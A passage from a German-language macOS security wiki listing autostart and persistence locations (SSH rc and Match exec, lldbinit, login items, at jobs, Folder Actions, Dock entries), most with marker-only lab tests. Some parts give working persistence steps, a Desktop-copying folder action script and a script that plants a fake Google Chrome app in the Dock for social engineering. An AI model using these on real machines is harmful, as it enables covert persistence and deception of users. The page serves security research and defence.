printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim verfügt über einen separaten Pfad für die Benutzerkonfiguration, `$XDG_CONFIG_HOME/nvim/init.lua` oder `init.vim`, und lädt auch Skripte in seinem `plugin/` Laufzeitverzeichnisse gemäß seiner [Dokumentation zum Start](https://neovim.io/doc/user/starting/). Neovim war auf dem macOS-26.5.2-Testgerät nicht installiert, daher wurde diese Variante dort nicht ausgeführt.

### <span class="translation-source-anchor" id="ssh-client-konfigurationsbefehle"></span><span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Befehle für die SSH-Client-Konfiguration

- **Schreibziel:** `~/.ssh/config`, oder einer anderen Datei, die sie bereits einbindet. Dies ist eine **Client**-Konfigurationsdatei; sie ist von der serverseitigen getrennt `~/.ssh/rc` nachfolgend beschrieben.
- **Auslöser:** Ein passender `ssh` Aufruf. `Match exec` führt einen lokalen Befehl aus, während der Client seine Konfiguration auswertet, selbst bei `ssh -G`, womit die Konfiguration ausgegeben wird, ohne eine Verbindung herzustellen. `ProxyCommand` wird ausgeführt, wenn der Client eine passende Verbindung herstellt. `LocalCommand` wird erst nach einer erfolgreichen Verbindung ausgeführt und erfordert `PermitLocalCommand yes` (der Standardwert ist `no`). Diese haben unterschiedliche Ausführungszeitpunkte und Voraussetzungen; das bloße Schreiben führt sie nicht aus. Siehe die ursprüngliche [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Ausführungsidentität:** Der ausführende lokale Benutzer `ssh`. Ein passender Host, eine anwendbare Konfigurationsdatei und jede erforderliche Verbindung sind notwendig. `ssh -F` kann eine andere Konfigurationsdatei auswählen.

Dieser PoC, der nur einen Marker verwendet, wurde mit dem SSH-Client von Apple unter macOS 26.5.2 ausgeführt. `-G` Übungen `Match exec` ohne eine Netzwerkverbindung herzustellen oder die tatsächliche SSH-Konfiguration des Benutzers zu lesen:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialisierungsdateien"></span><span class="translation-source-anchor" id="debugger-initialization-files"></span>Initialisierungsdateien des Debuggers

- **Schreibziel:** `~/.lldbinit` oder die höher priorisierte anwendungsspezifische Datei wie `~/.lldbinit-lldb`. LLDB liest beim Start des Debuggers eine davon. Eine `.lldbinit` im aktuellen Verzeichnis wird standardmäßig **nicht** ausgeführt; der Benutzer muss `target.load-cwd-lldbinit` aktivieren oder `--local-lldbinit` übergeben. Siehe das [LLDB-Handbuch](https://lldb.llvm.org/man/lldb.html).
- **Auslöser und Identität:** Der Benutzer startet LLDB ohne `--no-lldbinit`; die Befehle werden mit den Rechten dieses Benutzers ausgeführt. Das bloße Öffnen eines Projekts bedeutet nicht, dass die `.lldbinit` des Projekts ausgeführt wird.

Der folgende Test, der nur einen Marker verwendete, wurde mit LLDB unter macOS 26.5.2 in einer isolierten Home- und Arbeitsverzeichnisumgebung durchgeführt:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Für **GDB** führt die [Upstream-Dokumentation zum Startverhalten](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) unter macOS zuerst `$HOME/Library/Preferences/gdb/gdbinit` und dann `~/.gdbinit` auf. Eine `.gdbinit` im aktuellen Verzeichnis unterliegt dem [sicheren Pfad für das automatische Laden](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), und `-nx`/`-nh` unterdrücken Initialisierungsdateien. GDB war auf dem Test-Mac nicht installiert, daher wurde diese Variante nicht lokal ausgeführt.

### SSHRC

Beschreibung: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Dafür muss ssh jedoch aktiviert und verwendet werden
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - SSH hatte früher FDA-Zugriff

#### <span class="translation-source-anchor" id="location-12"></span>Speicherort

- **`~/.ssh/rc`**
  - **Auslöser**: Anmeldung über ssh
- **`/etc/ssh/sshrc`**
  - Root-Rechte erforderlich
  - **Auslöser**: Anmeldung über ssh

> [!CAUTION]
> Zum Aktivieren von ssh ist vollständiger Festplattenzugriff erforderlich:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Beschreibung & Ausnutzung

Sofern nicht `PermitUserRC no` in `/etc/ssh/sshd_config` festgelegt ist, werden standardmäßig die Skripte **`/etc/ssh/sshrc`** und **`~/.ssh/rc`** ausgeführt, wenn sich ein Benutzer **über SSH anmeldet**.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Anmeldeobjekte**

Ausführlicher Bericht: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Dazu muss jedoch `osascript` mit Argumenten ausgeführt werden
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Speicherorte

- **Registrierte Anmeldeobjekt-Hilfs-App:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (üblicher Speicherort innerhalb eines App-Bundles).
  - **Auslöser:** Die Registrierung kann die Hilfs-App sofort starten; danach startet sie bei späteren Benutzeranmeldungen, sofern sie genehmigt wurde.
- **Registrierter Agent/Daemon innerhalb eines App-Bundles:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` oder `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Auslöser:** Ein genehmigter Agent kann bei der Registrierung und bei späteren Anmeldungen starten; ein genehmigter Daemon startet beim Systemstart. Ein Daemon erfordert die Genehmigung durch einen Administrator.

#### <span class="translation-source-anchor" id="description-3"></span>Beschreibung

Unter **Systemeinstellungen → Allgemein → Anmeldeobjekte & Erweiterungen** können Benutzer Anmeldeobjekte und Hintergrundobjekte überprüfen. macOS 13 und neuere Versionen stellen [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) bereit, um in App-Bundles enthaltene Anmeldeobjekte, Launch Agents und Launch Daemons zu registrieren. Das [`register()` Verhalten](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) unterscheidet sich je nach Typ und Genehmigungsstatus. **Eine Hilfs-App in ein App-Bundle zu schreiben, reicht nicht aus, um ein neues Anmeldeobjekt zu registrieren.** Ist dagegen die ausführbare Datei einer bereits registrierten Hilfs-App beschreibbar, kann eine Änderung dieser Datei ihren nächsten Start beeinflussen, ohne dass eine erneute Registrierung erforderlich ist; prüfen Sie zuvor den tatsächlichen Pfad und die Code-Signing-Prüfungen.

Im Folgenden wird eine schreibgeschützte Möglichkeit beschrieben, auf einem Mac nach Hilfs-Apps innerhalb von App-Bundles zu suchen; dabei wird keine davon registriert oder gestartet:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Bei einer gebündelten Launch-Plist wird `BundleProgram` **relativ zum Stammverzeichnis des App-Bundles** aufgelöst (zum Beispiel `Contents/MacOS/Helper`), wie [Apples Anleitung zur Migration von Service Management](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos) vorgibt. Eine schreibgeschützte Bestandsaufnahme mit `/Applications` auf dem Forschungs-Mac fand 14 Einträge für gebündelte Hilfsprogramme und fünf `BundleProgram`-Deklarationen; alle fünf Ziele ließen sich auflösen, und zwei bestanden eine Prüfung auf Schreibbarkeit durch den Benutzer. Diese Prüfung belegt **nicht**, dass eines der beiden Hilfsprogramme registriert, aktiviert, nach der Signaturprüfung ausführbar oder aus einer Sandbox erreichbar ist. `sfltool dumpbtm` listete auf diesem Mac 150 Datensätze mit Namen auf; es dient als Inspektionshilfe und ist kein Nachweis dafür, dass jeder Datensatz ausgeführt wird.

Ältere Anmeldeobjekte lassen sich auch über Apple-Events verwalten. Sie können über die Befehlszeile aufgelistet, hinzugefügt und entfernt werden. Das Hinzufügen ändert allerdings die dauerhaft gespeicherte Anmeldekonfiguration des Benutzers und kann eine Automation-Genehmigung erfordern:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` ist ein Implementierungsdetail und kein unterstützter Ort, an dem sich durch einfaches Schreiben einer Datei eine Payload installieren lässt. Die ältere `SMLoginItemSetEnabled`-API wurde für neue Hilfsprogramme durch `SMAppService` abgelöst; der zuvor auf dieser Seite genannte Pfad `/var/db/com.apple.xpc.launchd/loginitems.501.plist` war auf dem Testrechner mit macOS 26.5.2 nicht vorhanden. Verwende bei der Beurteilung moderner Login-Items die Registrierungs-API und den in der Systemoberfläche angezeigten Status statt eines angenommenen Datenbankpfads.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP als Login-Item

(Siehe den vorherigen Abschnitt über Login-Items; dies ist eine Ergänzung.)

Wenn du eine **ZIP**-Datei als **Login-Item** speicherst, öffnet **`Archive Utility`** sie. Wenn die ZIP-Datei beispielsweise in **`~/Library`** gespeichert war und den Ordner **`LaunchAgents/file.plist`** mit einer Backdoor enthielt, wird dieser Ordner erstellt (standardmäßig ist er nicht vorhanden) und die plist hinzugefügt. Wenn sich der Benutzer das nächste Mal anmeldet, wird **die in der plist angegebene Backdoor ausgeführt**.

Eine weitere Möglichkeit wäre, die Dateien **`.bash_profile`** und **`.zshenv`** im HOME-Verzeichnis des Benutzers zu erstellen. So würde diese Technik auch dann funktionieren, wenn der Ordner LaunchAgents bereits vorhanden ist.

### At

Ausarbeitung: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Nützlich zum Umgehen der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Dafür musst du jedoch **`at`** **ausführen**, und es muss **aktiviert** sein
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Ort

- Du musst **`at`** **ausführen**, und es muss **aktiviert** sein

#### <span class="translation-source-anchor" id="description-4"></span>**Beschreibung**

`at`-Tasks sind dafür vorgesehen, **einmalige Aufgaben zu planen**, die zu bestimmten Zeiten ausgeführt werden. Anders als Cron-Jobs werden `at`-Tasks nach ihrer Ausführung automatisch entfernt. Wichtig ist, dass diese Tasks Systemneustarts überdauern und daher unter bestimmten Bedingungen ein potenzielles Sicherheitsrisiko darstellen.<sup>[[16]](#references)</sup>

Das mitgelieferte `com.apple.atrun.plist` enthält `Disabled = true`, aber launchd verwaltet die tatsächlich wirksamen Aktivierungs- und Deaktivierungsüberschreibungen separat. Auf dem Testrechner mit macOS 26.5.2 meldete `launchctl print-disabled system` `com.apple.atrun` trotz dieses Schlüssels im mitgelieferten Element als **aktiviert**. Prüfe den tatsächlich wirksamen Status, bevor du behauptest, dass `at`-Jobs ausgeführt werden:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Ein Administrator kann einen deaktivierten `atrun`-Dienst mit `launchctl` aktivieren; das folgende historische Beispiel ändert den Status eines Systemdienstes und wurde auf dem für die Untersuchung verwendeten Mac **nicht** ausgeführt:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Dadurch wird in einer Stunde eine Datei erstellt:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Überprüfe die Job-Warteschlange mit `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Oben sind zwei geplante Jobs zu sehen. Mit `at -c JOBNUMBER` können wir die Details des Jobs ausgeben.

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Wenn AT-Aufgaben nicht aktiviert sind, werden die erstellten Aufgaben nicht ausgeführt.

Die **Job-Dateien** befinden sich unter `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Der Dateiname enthält die Warteschlange, die Jobnummer und den Zeitpunkt, zu dem der Job ausgeführt werden soll. Sehen wir uns zum Beispiel `a0001a019bdcd2` an.

- `a` - das ist die Warteschlange
- `0001a` - die Jobnummer in Hexadezimaldarstellung, `0x1a = 26`
- `019bdcd2` - der Zeitpunkt in Hexadezimaldarstellung. Er gibt die seit der Unix-Epoche vergangenen Minuten an. `0x019bdcd2` entspricht dezimal `26991826`. Multiplizieren wir diesen Wert mit 60, erhalten wir `1619509560`, was `GMT: 2021. April 27., Tuesday 7:46:00` entspricht.

Wenn wir die Jobdatei ausgeben, finden wir darin dieselben Informationen, die wir mit `at -c` erhalten haben.

### <span class="translation-source-anchor" id="kalenderhinweise-zum-öffnen-von-dateien"></span><span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Benachrichtigungen zum Öffnen von Dateien in Kalender

- **Schreibziel:** Ein ausführbares App-Bundle oder eine andere Datei, die **bereits** in der benutzerdefinierten Benachrichtigung **Datei öffnen** eines Kalenderereignisses ausgewählt ist. Zum Erstellen oder Bearbeiten der Benachrichtigung selbst ist über Kalender oder eine akzeptierte Kalenderdatenquelle Zugriff auf dieses Kalenderereignis erforderlich; das Schreiben in eine beliebige Datei erstellt keine Benachrichtigung.
- **Auslöser:** Der geplante Zeitpunkt der Benachrichtigung auf einem Mac, auf dem Kalender das Ereignis verarbeitet. Bei einem wiederkehrenden Ereignis kann die Aktion wiederholt werden. [Apples aktueller Kalenderleitfaden](https://support.apple.com/guide/calendar/icl1012/mac) bestätigt die Benachrichtigungsoption **Eigene → Datei öffnen** unter macOS 26.
- **Ausführungsidentität und Voraussetzungen:** Kalender öffnet die ausgewählte Datei für den angemeldeten Benutzer über die ihr zugeordnete Anwendung. Beim Starten eines App-Bundles kann dessen Code als dieser Benutzer ausgeführt werden, sofern Gatekeeper, Quarantäne und andere macOS-Prüfungen dies zulassen. Eine einfache Skriptdatei wird möglicherweise nur in einem Editor geöffnet; allein ihre Dateiendung belegt keine Codeausführung.

Um einen möglichen Kandidaten sicher zu beurteilen, prüfen Sie in Kalender die Benachrichtigung des Ereignisses und die Berechtigungen der ausgewählten Datei. Dieser Pfad wurde anhand von Apples Leitfaden dokumentiert und auf dem Forschungs-Mac **nicht** ausgeführt, da ein Test einen aktiven Kalender verändern und das Warten auf ein Desktop-Ereignis erfordern würde. Für einen Test in einem Wegwerfkonto kann ein App-Bundle ausgewählt werden, das lediglich eine Markierung erzeugt. Anschließend lässt sich eine Benachrichtigung „Datei öffnen“ für die nahe Zukunft festlegen, der Start bestätigen und danach das Ereignis samt App löschen.

### <span class="translation-source-anchor" id="shortcuts-automationen-unter-macos"></span><span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Shortcuts-Automatisierungen unter macOS

- **Schreibziel:** Eine ausführbare Datei, auf die **bereits** eine Aktion eines Kurzbefehls verweist, oder ein vorhandener Kurzbefehl, den ein berechtigter Benutzer bearbeiten kann. Eine beliebige `.shortcut`-Datei oder ein Schreibzugriff auf eine undokumentierte Shortcuts-Datenbank ist keine unterstützte Methode zur Registrierung einer Automatisierung.
- **Auslöser und Identität:** Ein zuvor konfiguriertes und aktiviertes Automatisierungsereignis, etwa eine Tageszeit oder ein App-Ereignis, ruft den Kurzbefehl für den angemeldeten Benutzer auf. [Apples aktueller Leitfaden zur Automatisierung auf dem Mac](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) führt unterstützte Ereignisse auf, erklärt, wann eine Automatisierung ohne Nachfrage ausgeführt werden kann, und beschreibt das Entfernen eines Auslösers. Laut [Apples Datenschutzleitfaden für Kurzbefehle](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) muss für Skriptaktionen **Ausführen von Skripten erlauben** aktiviert sein; einzelne Aktionen können dennoch Berechtigungen anfordern.

Dies ist ein bedingter Pfad von Schreibzugriff zu Codeausführung, **aber nur, wenn die bestehende Aktion ein beschreibbares Ziel lädt**. Das Erstellen einer neuen Automatisierung über die Benutzeroberfläche ändert aktive Einstellungen und wurde auf dem Forschungs-Mac nicht versucht. In einem Wegwerfkonto kann der Kontoinhaber einen Kurzbefehl für eine bestimmte Tageszeit konfigurieren, dessen Skript `/tmp/ht-shortcuts-marker` berührt, die erforderlichen Berechtigungen aktivieren und nach dem Ereignis die Markierung überprüfen. Danach kann er die Automatisierung, den Kurzbefehl und die Markierung löschen.

### <span class="translation-source-anchor" id="automator-aktionen-und-quick-actions"></span><span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Automator-Aktionen und Schnellaktionen

- **Schreibziele:** `~/Library/Automator/*.action` (Benutzer) und `/Library/Automator/*.action` (Administrator) für Aktions-Bundles. Ein gespeicherter Schnellaktions-Workflow liegt üblicherweise in `~/Library/Services/*.workflow`; prüfen Sie den tatsächlichen Workflow-Pfad, den der Benutzer ausgewählt hat. [Apples Automator-Framework-Referenz](https://developer.apple.com/documentation/automator) führt die Verzeichnisse auf, in denen nach Aktionen gesucht wird.
- **Auslöser:** Automator lädt verfügbare Aktions-Bundles beim Start, die Aufgabe einer Aktion wird jedoch erst ausgeführt, wenn ein Workflow läuft, der sie verwendet. Eine Schnellaktion wird ausgeführt, wenn der Benutzer sie im Finder, unter „Dienste“ oder in einem anderen dafür vorgesehenen Menü auswählt. Ein Ordneraktions-Workflow wird ausgeführt, wenn seinem **bereits zugeordneten** Ordner Elemente hinzugefügt werden; ein Kalenderalarm-Workflow wird zum Zeitpunkt seines Ereignisses ausgeführt. [Apples Workflow-Typen](https://support.apple.com/guide/automator/aut7cac58839/mac) unterscheiden zwischen diesen Ereignissen. Das bloße Schreiben einer Aktion oder eines Workflows ordnet weder einem Ordner eine Aktion zu noch plant es ein Kalenderereignis.
- **Ausführungsidentität und Voraussetzungen:** Das Konto, unter dem der Workflow ausgeführt wird; Automator oder die aufrufende App muss die Aktion laden, und alle aktuell geltenden Prüfungen der Codesignatur oder Datenschutzberechtigungen müssen dies zulassen. Ein beschreibbares Aktions-Bundle, auf das ein aktiver Workflow bereits verweist, ist ein anderer Fall als die Installation einer neuen Aktion und das Warten auf ihre Auswahl.

Die Benutzerverzeichnisse `Automator` und `Services` waren auf dem macOS-26.5.2-Test-Mac vorhanden; `/Library/Automator` fehlte. Es wurde kein aktiver Workflow erstellt, zugeordnet oder ausgeführt. Verwenden Sie ein Wegwerfkonto und eine Aktion beziehungsweise einen Workflow, die lediglich eine Markierung erzeugen, um einen bestimmten Ladepfad zu überprüfen. Der separate Abschnitt [Ordneraktionen](#folder-actions) behandelt diese Ereignisquelle ausführlicher.

### <span class="translation-source-anchor" id="folder-actions"></span>Ordneraktionen

Beschreibung: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Beschreibung: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Dafür müssen Sie jedoch `osascript` mit Argumenten aufrufen können, um **`System Events`** zu kontaktieren und Ordneraktionen konfigurieren zu können
- TCC-Umgehung: [🟠](https://emojipedia.org/large-orange-circle)
  - Es verfügt über einige grundlegende TCC-Berechtigungen, etwa für Schreibtisch, Dokumente und Downloads

#### <span class="translation-source-anchor" id="location-14"></span>Speicherort

- **`/Library/Scripts/Folder Action Scripts`**
  - Root-Rechte erforderlich
  - **Auslöser**: Zugriff auf den angegebenen Ordner
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Auslöser**: Zugriff auf den angegebenen Ordner

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Beschreibung und Ausnutzung

Ordneraktionen sind Skripte, die durch Änderungen an einem Ordner automatisch ausgelöst werden, etwa durch das Hinzufügen oder Entfernen von Elementen oder durch andere Aktionen wie das Öffnen oder Ändern der Größe des Ordnerfensters. Diese Aktionen lassen sich für verschiedene Aufgaben nutzen und auf unterschiedliche Weise auslösen, beispielsweise über die Finder-Benutzeroberfläche oder Terminalbefehle.<sup>[[17]](#references)[[18]](#references)</sup>

Zum Einrichten von Ordneraktionen stehen Ihnen beispielsweise folgende Möglichkeiten zur Verfügung:

1. Einen Ordneraktions-Workflow mit [Automator](https://support.apple.com/guide/automator/welcome/mac) erstellen und als Dienst installieren.
2. Über die Einrichtung von Ordneraktionen im Kontextmenü eines Ordners manuell ein Skript zuordnen.
3. Mit OSAScript Apple-Event-Nachrichten an `System Events.app` senden, um eine Ordneraktion programmgesteuert einzurichten.
   - Diese Methode ist besonders nützlich, um die Aktion im System zu verankern und so ein gewisses Maß an Persistenz zu erreichen.

Das folgende Skript ist ein Beispiel dafür, was durch eine Ordneraktion ausgeführt werden kann:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Um das obige Skript für Folder Actions nutzbar zu machen, kompilieren Sie es mit:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Nachdem das Skript kompiliert wurde, richten Sie Folder Actions ein, indem Sie das folgende Skript ausführen. Dieses Skript aktiviert Folder Actions systemweit und verknüpft das zuvor kompilierte Skript mit dem Desktop-Ordner.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Führe das Setup-Skript wie folgt aus:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- So implementierst du diese Persistenz über die GUI:

Dies ist das Skript, das ausgeführt wird:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Kompiliere es mit: `osacompile -l JavaScript -o folder.scpt source.js`

Verschiebe es nach:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Öffne dann die App `Folder Actions Setup`, wähle den **Ordner, den du überwachen möchtest**, und wähle in deinem Fall **`folder.scpt`** aus (in meinem Fall habe ich es output2.scp genannt):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Wenn du diesen Ordner jetzt mit dem **Finder** öffnest, wird dein Skript ausgeführt.

Diese Konfiguration wurde im **plist** unter **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** im Base64-Format gespeichert.

Versuchen wir nun, diese Persistenz ohne GUI-Zugriff einzurichten:

1. **Kopiere `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** nach `/tmp`, um eine Sicherungskopie anzulegen:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Entferne** die Ordneraktionen, die du gerade eingerichtet hast:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Jetzt haben wir eine leere Umgebung.

3. Kopiere die Sicherungsdatei: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Öffne die Folder Actions Setup.app, damit sie diese Konfiguration einliest: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Bei mir hat das allerdings nicht funktioniert, aber das sind die Anweisungen aus dem Bericht :(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Dock-Verknüpfungen

Bericht: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Dafür muss allerdings eine bösartige Anwendung im System installiert sein
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Speicherort

- `~/Library/Preferences/com.apple.dock.plist`
  - **Auslöser**: Wenn der Benutzer im Dock auf die App klickt

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Beschreibung und Ausnutzung

Alle Anwendungen, die im Dock erscheinen, sind im folgenden plist angegeben: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Es ist möglich, **eine Anwendung hinzuzufügen**, und zwar einfach mit:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Mit etwas **Social Engineering** könntest du **dich beispielsweise im Dock als Google Chrome ausgeben** und tatsächlich dein eigenes Skript ausführen:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Eingabemethoden

- **Schreibziel:** Ein App-Bundle für eine Eingabemethode mit ausführbarem Code, installiert in `~/Library/Input Methods/` (Benutzer) oder `/Library/Input Methods/` (Administrator). Dies unterscheidet sich von Apples `.inputplugin`-Dateien für die Tastaturbelegung im Klartext, die für sich genommen keine Payload mit beliebigem Code sind.
